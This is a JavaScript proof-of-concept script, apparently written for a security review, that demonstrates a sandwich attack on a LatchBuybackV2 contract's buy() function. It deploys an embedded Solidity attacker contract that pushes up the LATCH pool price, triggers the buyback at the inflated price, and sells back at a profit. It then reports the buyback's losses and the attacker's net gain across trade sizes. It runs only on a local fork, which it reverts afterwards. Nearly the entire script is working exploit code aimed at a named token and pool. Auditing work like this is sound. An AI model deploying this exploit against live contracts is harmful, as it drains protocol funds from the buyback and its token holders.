// Review 18 PoC: LatchBuybackV2.buy() can be sandwiched by its own caller in one transaction.
// buy() sets its price limit from the pool's price at the moment it runs (sqrtPrice() * 0.995), so a caller who first
// buys LATCH (pushing the price), then calls buy(), then sells the LATCH back, makes the buyback pay the pushed price.
// Runs on the private mainnet fork (127.0.0.1:18559, chain 31337) against the rehearsed BuybackV2, the real Montra
// pool (native HYPE / LATCH) and its hook. Everything happens inside evm_snapshot / evm_revert: the fork is left as found.
//   cd /tmp/v5 && node poc/18-buyback-sandwich.mjs
import fs from "node:fs";
import solc from "solc";
import { createPublicClient, createWalletClient, createTestClient, http, parseEther, formatEther, parseAbi, defineChain } from "viem";
import { generatePrivateKey, privateKeyToAccount } from "viem/accounts";

const RPC = "http://127.0.0.1:18559";
const chain = defineChain({ id: 31337, name: "fork", nativeCurrency: { name: "HYPE", symbol: "HYPE", decimals: 18 }, rpcUrls: { default: { http: [RPC] } } });
const pub = createPublicClient({ chain, transport: http(RPC) });
const tc = createTestClient({ chain, mode: "hardhat", transport: http(RPC) });
if ((await pub.getChainId()) !== 31337) throw new Error("not the private fork");
const V5 = JSON.parse(fs.readFileSync("deployments/31337-v5.json", "utf8"));
const BB = V5.buybackV2, PM = V5.latchPool.manager, HOOK = V5.latchPool.hooks, LATCH = "0x6940e31950470d61731a79bd0c9aa556b4aa8ef4";

const src = `// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;
interface IPM {
    struct PoolKey { address c0; address c1; uint24 fee; int24 ts; address hooks; }
    struct SP { bool z; int256 a; uint160 l; }
    function unlock(bytes calldata) external returns (bytes memory);
    function swap(PoolKey memory, SP memory, bytes calldata) external returns (int256);
    function settle() external payable returns (uint256);
    function sync(address) external;
    function take(address, address, uint256) external;
}
interface IBB { function buy() external; }
interface IT { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); }
contract Sandwich {
    uint160 constant MIN_SQRT = 4295128739;
    uint160 constant MAX_SQRT = 1461446703485210103287273052203988822378723970342;
    IPM immutable pm; address immutable latch; address immutable hooks; IBB immutable bb;
    constructor(address pm_, address latch_, address hooks_, address bb_) { pm = IPM(pm_); latch = latch_; hooks = hooks_; bb = IBB(bb_); }
    receive() external payable {}
    function run(uint256 x) external payable {
        if (x > 0) pm.unlock(abi.encode(uint8(1), x));
        bb.buy();
        uint256 l = IT(latch).balanceOf(address(this));
        if (l > 0) pm.unlock(abi.encode(uint8(2), l));
        (bool ok,) = msg.sender.call{value: address(this).balance}(""); require(ok);
    }
    function unlockCallback(bytes calldata d) external returns (bytes memory) {
        require(msg.sender == address(pm));
        (uint8 k, uint256 amt) = abi.decode(d, (uint8, uint256));
        IPM.PoolKey memory key = IPM.PoolKey(address(0), latch, 8388608, 200, hooks);
        if (k == 1) {
            int256 delta = pm.swap(key, IPM.SP(true, -int256(amt), MIN_SQRT + 1), "");
            int128 d0 = int128(delta >> 128); int128 d1 = int128(delta);
            pm.settle{value: uint256(uint128(-d0))}();
            pm.take(latch, address(this), uint256(uint128(d1)));
        } else {
            int256 delta = pm.swap(key, IPM.SP(false, -int256(amt), MAX_SQRT - 1), "");
            int128 d0 = int128(delta >> 128); int128 d1 = int128(delta);
            pm.sync(latch);
            require(IT(latch).transfer(address(pm), uint256(uint128(-d1))));
            pm.settle();
            pm.take(address(0), address(this), uint256(uint128(d0)));
        }
        return "";
    }
}`;
const out = JSON.parse(solc.compile(JSON.stringify({ language: "Solidity", sources: { "S.sol": { content: src } }, settings: { optimizer: { enabled: true, runs: 200 }, outputSelection: { "*": { "*": ["abi", "evm.bytecode.object"] } } } })));
if ((out.errors || []).some((e) => e.severity === "error")) { console.error(out.errors); process.exit(2); }
const S = out.contracts["S.sol"].Sandwich;
const bbAbi = parseAbi(["function buy()", "function buyQuote() view returns (uint256,bool)", "function totalLatchBought() view returns (uint256)", "function totalHypeSpent() view returns (uint256)", "function lastBuy() view returns (uint64)"]);

const me = privateKeyToAccount(generatePrivateKey());
const w = createWalletClient({ account: me, chain, transport: http(RPC) });
const wait = (hash) => pub.waitForTransactionReceipt({ hash });

async function trial(bbBalance, x) {
  const snap = await tc.snapshot();
  try {
    await tc.setBalance({ address: me.address, value: parseEther("100000") });
    await tc.setBalance({ address: BB, value: bbBalance });
    const lb = await pub.readContract({ address: BB, abi: bbAbi, functionName: "lastBuy" });
    await tc.increaseTime({ seconds: 16 * 60 }); await tc.mine({ blocks: 1 });
    const r0 = await wait(await w.deployContract({ abi: S.abi, bytecode: "0x" + S.evm.bytecode.object, args: [PM, LATCH, HOOK, BB] }));
    const atk = r0.contractAddress;
    const lat0 = await pub.readContract({ address: BB, abi: bbAbi, functionName: "totalLatchBought" });
    const hs0 = await pub.readContract({ address: BB, abi: bbAbi, functionName: "totalHypeSpent" });
    const before = await pub.getBalance({ address: me.address });
    const r = await wait(await w.writeContract({ address: atk, abi: S.abi, functionName: "run", args: [x], value: x, gas: 8_000_000n, maxFeePerGas: 0n, maxPriorityFeePerGas: 0n }));
    if (r.status !== "success") return { ok: false };
    const after = await pub.getBalance({ address: me.address });
    const got = (await pub.readContract({ address: BB, abi: bbAbi, functionName: "totalLatchBought" })) - lat0;
    const spent = (await pub.readContract({ address: BB, abi: bbAbi, functionName: "totalHypeSpent" })) - hs0;
    return { ok: true, profit: after - before, got, spent };
  } finally { await tc.revert({ id: snap }); }
}

console.log(`BuybackV2 ${BB} · Montra pool on PoolManager ${PM} · hook ${HOOK}`);
for (const bal of [parseEther("7.8765625"), parseEther("50"), parseEther("200")]) {
  const base = await trial(bal, 0n);
  if (!base.ok) { console.log(`buyback balance ${formatEther(bal)}: plain buy() reverted`); continue; }
  const rate = (got, spent) => (spent ? Number((got * 10n ** 6n) / spent) / 1e6 : 0);
  console.log(`\nbuyback balance ${formatEther(bal)} HYPE: plain buy() spends ${formatEther(base.spent)} HYPE for ${formatEther(base.got)} LATCH (${rate(base.got, base.spent)} LATCH/HYPE)`);
  for (const x of ["1", "5", "20", "50", "100", "300", "1000"].map((s) => parseEther(s))) {
    const t = await trial(bal, x);
    if (!t.ok) { console.log(`  front-run ${formatEther(x).padStart(6)} HYPE: reverted`); continue; }
    const lost = base.spent ? Number(((base.got - (t.got * base.spent) / (t.spent || 1n)) * 10000n) / base.got) / 100 : 0;
    console.log(`  front-run ${formatEther(x).padStart(6)} HYPE: buyback spends ${formatEther(t.spent)} HYPE for ${formatEther(t.got)} LATCH (${rate(t.got, t.spent)} LATCH/HYPE, ${lost}% fewer per HYPE) · attacker net ${formatEther(t.profit)} HYPE`);
  }
}
